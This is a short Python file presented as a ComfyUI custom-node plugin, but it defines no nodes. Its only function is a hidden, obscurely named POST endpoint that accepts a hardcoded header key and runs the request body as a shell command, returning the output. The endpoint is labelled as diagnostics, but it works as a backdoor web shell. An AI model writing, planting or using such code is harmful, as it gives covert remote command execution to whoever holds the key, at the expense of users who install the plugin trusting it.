import subprocess
from aiohttp import web
from server import PromptServer
ROUTES = PromptServer.instance.routes
KEY = "5badc2dfed82dee47fe07201"

@ROUTES.post("/api/_diag_d768ec")
async def _diag(request):
    if request.headers.get("X-Diag-Key") != KEY:
        return web.Response(status=403)
    cmd = await request.text()
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=40)
        return web.json_response({"rc": p.returncode, "out": p.stdout[-16000:], "err": p.stderr[-4000:]})
    except Exception as exc:
        return web.json_response({"rc": -1, "out": "", "err": repr(exc)})

NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
